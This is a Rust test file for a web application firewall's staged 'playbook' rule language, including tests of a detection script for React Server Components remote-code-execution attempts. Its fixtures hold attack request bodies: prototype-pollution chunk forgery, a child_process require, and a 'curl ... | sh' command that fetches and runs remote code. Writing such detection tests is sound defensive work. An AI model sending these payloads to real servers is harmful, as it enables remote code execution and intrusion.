use std::{collections::HashSet, net::IpAddr, sync::Arc};

use http::{HeaderMap, HeaderName, HeaderValue, Method, Uri};

use super::*;

const MINUTE: i64 = 60_000;

fn build(source: &str) -> Arc<Runtime> {
    Runtime::new(
        compile(source, None).expect("script compiles"),
        Limits::default(),
    )
}

fn info(ip: &str, method: &str, uri: &str, headers: &[(&str, &str)]) -> RequestInfo {
    let mut map = HeaderMap::new();
    for (name, value) in headers {
        map.append(
            HeaderName::from_bytes(name.as_bytes()).unwrap(),
            HeaderValue::from_str(value).unwrap(),
        );
    }
    RequestInfo::from_http(
        ip.parse::<IpAddr>().unwrap(),
        &Method::from_bytes(method.as_bytes()).unwrap(),
        &uri.parse::<Uri>().unwrap(),
        &map,
    )
}

fn error(source: &str) -> String {
    compile(source, None)
        .expect_err("script is rejected")
        .to_string()
}

const BASIC: &str = r#"
playbook demo {
  mode block
  window 10m
  stage a { when path startswith "/a" do score +10 }
  stage b { after a within 2m  when path startswith "/b" do score +30, deny }
  escalate at 40 { block 1h }
}
"#;

#[test]
fn stages_advance_in_order_only() {
    let runtime = build(BASIC);
    let mut early = runtime.session(info("10.0.0.1", "GET", "/b", &[]));
    assert!(early.head_at(0).deny.is_none(), "b before a does nothing");
    let mut first = runtime.session(info("10.0.0.1", "GET", "/a", &[]));
    assert!(first.head_at(MINUTE).deny.is_none());
    let mut second = runtime.session(info("10.0.0.1", "GET", "/b", &[]));
    let outcome = second.head_at(2 * MINUTE);
    let verdict = outcome.enforced().expect("b after a is denied");
    assert_eq!(verdict.reason(), "playbook:demo:b");
}

#[test]
fn within_limits_the_gap_between_stages() {
    let runtime = build(BASIC);
    runtime
        .session(info("10.0.0.2", "GET", "/a", &[]))
        .head_at(0);
    let late = runtime
        .session(info("10.0.0.2", "GET", "/b", &[]))
        .head_at(3 * MINUTE);
    assert!(late.deny.is_none(), "three minutes is past `within 2m`");
}

#[test]
fn visitors_do_not_share_progress() {
    let runtime = build(BASIC);
    runtime
        .session(info("10.0.0.3", "GET", "/a", &[]))
        .head_at(0);
    let other = runtime
        .session(info("10.0.0.4", "GET", "/b", &[]))
        .head_at(1000);
    assert!(other.deny.is_none());
}

#[test]
fn escalation_blocks_the_visitor_afterwards() {
    let runtime = build(BASIC);
    runtime
        .session(info("10.0.0.5", "GET", "/a", &[]))
        .head_at(0);
    let hit = runtime
        .session(info("10.0.0.5", "GET", "/b", &[]))
        .head_at(1000);
    assert!(hit.enforced().is_some());
    let later = runtime
        .session(info("10.0.0.5", "GET", "/harmless", &[]))
        .head_at(30 * MINUTE);
    let verdict = later.enforced().expect("banned visitor is denied");
    assert!(verdict.banned);
    assert_eq!(verdict.reason(), "playbook:demo:banned");
    let after = runtime
        .session(info("10.0.0.5", "GET", "/harmless", &[]))
        .head_at(61 * MINUTE + 5000);
    assert!(after.deny.is_none(), "the ban expires");
}

#[test]
fn an_operator_can_lift_a_ban() {
    let runtime = build(BASIC);
    runtime
        .session(info("10.0.0.50", "GET", "/a", &[]))
        .head_at(0);
    runtime
        .session(info("10.0.0.50", "GET", "/b", &[]))
        .head_at(1000);
    let banned = runtime
        .session(info("10.0.0.50", "GET", "/", &[]))
        .head_at(2000);
    assert!(banned.enforced().is_some());
    assert_eq!(runtime.unban("10.0.0.50".parse().unwrap()), 1);
    let free = runtime
        .session(info("10.0.0.50", "GET", "/", &[]))
        .head_at(3000);
    assert!(free.deny.is_none());
}

#[test]
fn monitor_mode_reports_but_never_denies_or_bans() {
    let runtime = build(&BASIC.replace("mode block", "mode monitor"));
    runtime
        .session(info("10.0.0.6", "GET", "/a", &[]))
        .head_at(0);
    let hit = runtime
        .session(info("10.0.0.6", "GET", "/b", &[]))
        .head_at(1000);
    assert!(hit.enforced().is_none());
    assert!(hit.deny.is_some(), "the would-be verdict is still reported");
    assert!(!hit.events.is_empty());
    let later = runtime
        .session(info("10.0.0.6", "GET", "/x", &[]))
        .head_at(2000);
    assert!(later.deny.is_none());
    assert_eq!(runtime.status().bans, 0);
}

#[test]
fn times_counts_distinct_values_inside_the_window() {
    let source = r#"
playbook scan {
  mode block
  stage walk {
    when path startswith "/admin"
    times 3 distinct path in 1m
    do deny
  }
}"#;
    let runtime = build(source);
    let run = |path: &str, at: i64| {
        runtime
            .session(info("10.0.0.7", "GET", path, &[]))
            .head_at(at)
    };
    assert!(run("/admin/a", 0).deny.is_none());
    assert!(
        run("/admin/a", 1000).deny.is_none(),
        "same path counts once"
    );
    assert!(run("/admin/b", 2000).deny.is_none());
    assert!(run("/admin/c", 3000).deny.is_some());

    let slow = |path: &str, at: i64| {
        runtime
            .session(info("10.0.0.8", "GET", path, &[]))
            .head_at(at)
    };
    slow("/admin/a", 0);
    slow("/admin/b", 40_000);
    assert!(
        slow("/admin/c", 90_000).deny.is_none(),
        "first hit aged out"
    );
}

#[test]
fn body_windows_count_a_stage_once_per_request() {
    let source = r#"
playbook b {
  mode block
  stage twice {
    when body contains "needle"
    times 2
    do deny
  }
}"#;
    let runtime = build(source);
    let mut session = runtime.session(info("10.0.0.9", "POST", "/", &[]));
    session.head_at(0);
    assert!(session.body_at(b"a needle here", 1).deny.is_none());
    assert!(
        session.body_at(b"another needle here", 2).deny.is_none(),
        "one request is one hit"
    );
    let mut next = runtime.session(info("10.0.0.9", "POST", "/", &[]));
    next.head_at(10);
    assert!(next.body_at(b"needle", 11).deny.is_some());
}

#[test]
fn a_body_stage_can_follow_a_head_stage_in_one_request() {
    let source = r#"
playbook chain {
  mode block
  stage head { when header("x-probe") exists do score +1 }
  stage body { after head when body contains "payload" do deny }
}"#;
    let runtime = build(source);
    let mut session = runtime.session(info("10.0.1.1", "POST", "/", &[("x-probe", "1")]));
    assert!(session.head_at(0).deny.is_none());
    assert!(session.body_at(b"payload", 5).enforced().is_some());
    let mut without = runtime.session(info("10.0.1.2", "POST", "/", &[]));
    without.head_at(0);
    assert!(without.body_at(b"payload", 5).deny.is_none());
}

#[test]
fn rule_conditions_follow_the_built_in_rules() {
    let source = r#"
playbook r {
  mode block
  stage sqli { when rule("sqli-union-select", "sqli-time-based") do score +30 }
  stage again { after sqli when rule("sqli-information-schema") do deny }
}"#;
    let runtime = build(source);
    let mut session = runtime.session(info("10.0.1.3", "GET", "/", &[]));
    session.head_at(0);
    assert!(session.rule_at("sqli-union-select", 1).deny.is_none());
    assert!(
        session
            .rule_at("sqli-information-schema", 2)
            .enforced()
            .is_some()
    );
}

#[test]
fn state_is_bounded() {
    let program = compile(BASIC, None).unwrap();
    let runtime = Runtime::new(
        program,
        Limits {
            max_tracks: 8,
            max_bans: 8,
        },
    );
    for index in 0..200u32 {
        let ip = format!("10.1.{}.{}", index / 200, index % 200 + 1);
        runtime
            .session(info(&ip, "GET", "/a", &[]))
            .head_at(i64::from(index) * 2000);
    }
    let status = runtime.status();
    assert!(status.tracks <= 8, "{} tracks", status.tracks);
}

#[test]
fn tracks_expire_with_the_window() {
    let runtime = build(BASIC);
    runtime
        .session(info("10.0.2.1", "GET", "/a", &[]))
        .head_at(0);
    let outcome = runtime
        .session(info("10.0.2.1", "GET", "/b", &[]))
        .head_at(11 * MINUTE);
    assert!(outcome.deny.is_none());
}

#[test]
fn ipv6_visitors_share_a_track_per_64_bit_prefix() {
    let runtime = build(BASIC);
    runtime
        .session(info("2001:db8:1:2::1", "GET", "/a", &[]))
        .head_at(0);
    let outcome = runtime
        .session(info("2001:db8:1:2::ffff", "GET", "/b", &[]))
        .head_at(1000);
    assert!(outcome.enforced().is_some());
}

#[test]
fn operators_behave() {
    let source = r#"
playbook ops {
  mode block
  stage all {
    when method in ["post", "put"]
         and not ip in ["192.168.0.0/16"]
         and header("X-Token") startswith "ab"
         and path endswith ".php"
         and query contains "ID="
         and body_len >= 0
         and (user_agent == "curl/8" or user_agent ~ r"(?i)sqlmap")
         and content_type != "text/html"
    do deny
  }
}"#;
    let runtime = build(source);
    let request = |ip: &str, ua: &str| {
        info(
            ip,
            "POST",
            "/Admin%2Fx.PHP?id=7",
            &[("x-token", "abc"), ("user-agent", ua)],
        )
    };
    let hit = runtime.session(request("8.8.8.8", "SQLMap/1.7")).head_at(0);
    assert!(hit.enforced().is_some());
    let private = runtime.session(request("192.168.1.1", "curl/8")).head_at(0);
    assert!(private.deny.is_none());
    let other = runtime.session(request("8.8.4.4", "firefox")).head_at(0);
    assert!(other.deny.is_none());
}

#[test]
fn repeat_runs_the_actions_again() {
    let source = r#"
playbook p {
  mode block
  stage s { when path == "/x" repeat do score +1, deny }
}"#;
    let runtime = build(source);
    for at in 0..3 {
        let outcome = runtime
            .session(info("10.0.3.1", "GET", "/x", &[]))
            .head_at(at);
        assert!(outcome.enforced().is_some(), "round {at}");
    }
    let once = build(&source.replace(" repeat", ""));
    assert!(
        once.session(info("10.0.3.2", "GET", "/x", &[]))
            .head_at(0)
            .deny
            .is_some()
    );
    assert!(
        once.session(info("10.0.3.2", "GET", "/x", &[]))
            .head_at(1)
            .deny
            .is_none()
    );
}

#[test]
fn errors_point_at_the_line() {
    let text = error("playbook p {\n  stage s {\n    when bogus == \"x\"\n  }\n}");
    assert!(
        text.starts_with("3:10:") || text.starts_with("3:"),
        "{text}"
    );
    assert!(text.contains("unknown field `bogus`"), "{text}");
}

#[test]
fn the_compiler_rejects_bad_scripts() {
    let wrap = |inside: &str| format!("playbook p {{ {inside} }}");
    for (source, wanted) in [
        (wrap(""), "has no stage"),
        (wrap("stage s { do deny }"), "has no `when`"),
        (
            wrap("stage s { when path == \"/\" } stage s { when path == \"/\" }"),
            "defined twice",
        ),
        (
            wrap("stage s { after t when path == \"/\" } stage t { when path == \"/\" }"),
            "defined earlier",
        ),
        (wrap("stage s { when path ~ \"(\" }"), "does not compile"),
        (
            wrap("stage s { when body_len ~ \"x\" }"),
            "compared with a number",
        ),
        (
            wrap("stage s { when body_len contains 1 }"),
            "only supports",
        ),
        (
            wrap("stage s { when path > \"x\" }"),
            "only apply to `body_len`",
        ),
        (
            wrap("mode loud stage s { when path == \"/\" }"),
            "monitor or block",
        ),
        (
            wrap("window 1s stage s { when path == \"/\" }"),
            "between 10s and 7d",
        ),
        (
            wrap("stage s { when path == \"/\" times 0 }"),
            "between 1 and 256",
        ),
        (
            wrap("stage s { when path == \"/\" do block 1s, score +5000 }"),
            "-1000 and 1000",
        ),
        (
            wrap("stage s { when body contains \"a\" or rule(\"x\") }"),
            "cannot mix",
        ),
        (
            wrap("stage s { when path == \"/\" within 1m }"),
            "unknown stage statement",
        ),
        (
            wrap("stage s { when ip in [\"nonsense\"] }"),
            "not an IP address",
        ),
        (
            wrap("colour red stage s { when path == \"/\" }"),
            "unknown setting",
        ),
        (
            "playbook p { stage s { when path == \"/\" }".to_owned(),
            "not closed",
        ),
        (
            wrap("stage s { when path == \"unterminated }"),
            "unterminated",
        ),
    ] {
        let text = error(&source);
        assert!(text.contains(wanted), "{source:?}: {text}");
    }
    let duplicate = "playbook p { stage s { when path == \"/\" } }\n\
                     playbook p { stage s { when path == \"/\" } }";
    assert!(error(duplicate).contains("defined twice"));
}

#[test]
fn unknown_rules_are_reported_when_the_rule_set_is_known() {
    let source = r#"playbook p { stage s { when rule("nope") } }"#;
    let known: HashSet<String> = ["sqli-union-select".to_owned()].into();
    let error = compile(source, Some(&known)).unwrap_err().to_string();
    assert!(error.contains("unknown rule `nope`"), "{error}");
    assert!(compile(source, None).is_ok());
}

#[test]
fn comments_strings_and_raw_strings_lex() {
    let source = "# top\nplaybook p { # inline\n  title \"a \\\"quoted\\\" \\x41\"\n  stage s { when path ~ r#\"a\"b\"# do tag \"t\" } }";
    assert!(
        compile(source, None).is_ok(),
        "{:?}",
        compile(source, None).err()
    );
}

// --- the shipped React2Shell script --------------------------------------

const REACT2SHELL: &str = include_str!("testdata/react2shell.wxs");

fn react2shell() -> Arc<Runtime> {
    build(REACT2SHELL)
}

fn action(ip: &str, headers: &[(&str, &str)]) -> Session {
    let mut all = vec![("content-type", "multipart/form-data; boundary=x")];
    all.extend_from_slice(headers);
    react2shell().session(info(ip, "POST", "/", &all))
}

#[test]
fn react2shell_script_compiles_with_every_stage() {
    let program = compile(REACT2SHELL, None).unwrap();
    let names: Vec<&str> = program.playbooks[0]
        .stages
        .iter()
        .map(|stage| stage.name.as_str())
        .collect();
    assert_eq!(
        names,
        [
            "probe",
            "flight_markers",
            "exec_primitive",
            "shell_command",
            "chunk_forgery",
            "enumeration"
        ]
    );
}

#[test]
fn react2shell_ignores_ordinary_server_action_calls() {
    let mut session = action(
        "203.0.113.1",
        &[("next-action", "7f0a3c5e9b1d4f2a8c6e0b3d5a7f9c1e2b4d6f80")],
    );
    assert!(session.head_at(0).deny.is_none());
    let body = br#"------x
Content-Disposition: form-data; name="1_$ACTION_ID_7f0a"

------x
Content-Disposition: form-data; name="0"

["$K1","Ada Lovelace","I wrote a note about constructors and requiring things"]
------x--"#;
    let outcome = session.body_at(body, 1);
    assert!(outcome.deny.is_none(), "{outcome:?}");
    assert!(outcome.events.is_empty());
}

#[test]
fn react2shell_flags_a_probe_with_a_made_up_action_id() {
    let mut session = action("203.0.113.2", &[("next-action", "x")]);
    let outcome = session.head_at(0);
    assert!(outcome.deny.is_none(), "a probe alone only scores");
    assert!(outcome.events.iter().any(|event| event.stage == "probe"));
}

#[test]
fn react2shell_stops_a_forged_chunk_in_one_request() {
    let mut session = action("203.0.113.3", &[("next-action", "abc")]);
    session.head_at(0);
    let body = br#"{"then":"$1:__proto__:then","status":"resolved_model","reason":-1}"#;
    let verdict = session.body_at(body, 1);
    let verdict = verdict.enforced().expect("denied");
    assert_eq!(verdict.reason(), "rsc_rce:react2shell:chunk_forgery");
}

#[test]
fn react2shell_walks_the_full_chain_and_bans_the_address() {
    let runtime = react2shell();
    let headers = [
        ("content-type", "multipart/form-data; boundary=x"),
        ("next-action", "x"),
    ];
    let mut session = runtime.session(info("203.0.113.4", "POST", "/", &headers));
    session.head_at(0);
    // Marker and primitive without the strongest forgery signature.
    let body =
        br#"{"_prefix":"x","a":"$1:constructor:constructor","b":"require('child_process')"}"#;
    let outcome = session.body_at(body, 1);
    let stages: Vec<&str> = outcome.events.iter().map(|e| e.stage.as_str()).collect();
    assert!(stages.contains(&"flight_markers"), "{stages:?}");
    assert!(stages.contains(&"exec_primitive"), "{stages:?}");
    assert!(outcome.enforced().is_some());
    let again = runtime
        .session(info("203.0.113.4", "GET", "/", &[]))
        .head_at(60 * MINUTE);
    assert!(again.enforced().is_some_and(|verdict| verdict.banned));
}

#[test]
fn react2shell_does_not_judge_a_primitive_without_flight_markers() {
    let mut session = action("203.0.113.5", &[]);
    session.head_at(0);
    let outcome = session.body_at(b"my blog post about require('fs') and child_process", 1);
    assert!(outcome.deny.is_none(), "{outcome:?}");
}

#[test]
fn react2shell_escalates_when_probe_and_markers_meet() {
    let runtime = react2shell();
    let headers = [("next-action", "x"), ("content-type", "text/x-component")];
    let mut session = runtime.session(info("203.0.113.6", "POST", "/", &headers));
    session.head_at(0);
    let outcome = session.body_at(br#"{"_formData":{"get":"$1:a"}}"#, 1);
    assert!(
        outcome.enforced().is_some(),
        "15 + 40 reaches the threshold: {outcome:?}"
    );
}

#[test]
fn react2shell_records_the_shell_command_stage() {
    let runtime = react2shell();
    let headers = [
        ("next-action", "x"),
        ("content-type", "multipart/form-data"),
    ];
    let mut session = runtime.session(info("203.0.113.7", "POST", "/", &headers));
    session.head_at(0);
    let body = br#"{"_prefix":"process.mainModule.require('child_process').execSync('curl http://198.51.100.9/s | sh')"}"#;
    let outcome = session.body_at(body, 1);
    assert!(
        outcome
            .events
            .iter()
            .any(|event| event.stage == "shell_command" && event.message.contains("blocked")),
        "{outcome:?}"
    );
}

// --- loading and reloading ------------------------------------------------

fn scratch(name: &str) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("waf-playbook-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn a_missing_directory_is_an_empty_program() {
    let program = load_dir(&scratch("none").join("absent"), None).unwrap();
    assert!(program.playbooks.is_empty());
}

#[test]
fn load_dir_reads_every_wxs_file_and_reports_the_file() {
    let dir = scratch("files");
    std::fs::write(dir.join("a.wxs"), BASIC).unwrap();
    std::fs::write(dir.join("ignored.txt"), "not a script").unwrap();
    assert_eq!(load_dir(&dir, None).unwrap().playbooks.len(), 1);
    std::fs::write(
        dir.join("b.wxs"),
        "playbook x { stage s { when bogus == \"1\" } }",
    )
    .unwrap();
    let error = load_dir(&dir, None).unwrap_err().to_string();
    assert!(error.contains("b.wxs"), "{error}");
}

#[test]
fn reload_keeps_progress_while_the_stages_are_unchanged() {
    let dir = scratch("reload");
    std::fs::write(dir.join("a.wxs"), BASIC).unwrap();
    let runtime = Runtime::new(load_dir(&dir, None).unwrap(), Limits::default());
    runtime
        .session(info("10.9.0.1", "GET", "/a", &[]))
        .head_at(0);
    // A changed score does not change the stages: progress stays.
    std::fs::write(dir.join("a.wxs"), BASIC.replace("score +30", "score +31")).unwrap();
    reload(&dir, &runtime, None).unwrap();
    let hit = runtime
        .session(info("10.9.0.1", "GET", "/b", &[]))
        .head_at(1000);
    assert!(hit.enforced().is_some(), "progress survived the reload");
    // A new stage name is a different attack: progress is dropped.
    runtime
        .session(info("10.9.0.2", "GET", "/a", &[]))
        .head_at(0);
    std::fs::write(dir.join("a.wxs"), BASIC.replace("stage b", "stage c")).unwrap();
    reload(&dir, &runtime, None).unwrap();
    let fresh = runtime
        .session(info("10.9.0.2", "GET", "/b", &[]))
        .head_at(1000);
    assert!(fresh.deny.is_none());
}

#[test]
fn a_broken_reload_keeps_the_loaded_playbooks() {
    let dir = scratch("broken");
    std::fs::write(dir.join("a.wxs"), BASIC).unwrap();
    let runtime = Runtime::new(load_dir(&dir, None).unwrap(), Limits::default());
    std::fs::write(dir.join("a.wxs"), "playbook {").unwrap();
    assert!(reload(&dir, &runtime, None).is_err());
    assert_eq!(runtime.program().playbooks.len(), 1);
}
